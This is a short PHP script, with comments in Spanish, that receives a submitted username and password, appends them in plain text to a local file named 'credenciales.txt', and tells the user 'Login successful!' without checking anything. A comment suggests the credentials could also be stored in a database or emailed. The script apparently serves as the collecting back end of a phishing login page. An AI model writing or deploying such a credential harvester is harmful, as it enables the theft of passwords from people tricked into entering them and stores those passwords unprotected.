<?php
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $username = $_POST['username'];
    $password = $_POST['password'];

    // Aquí puedes guardar las credenciales en un archivo, base de datos, o enviarlas por correo
    file_put_contents('credenciales.txt', "Username: $username\nPassword: $password\n", FILE_APPEND);

    echo "Login successful!";
}
?>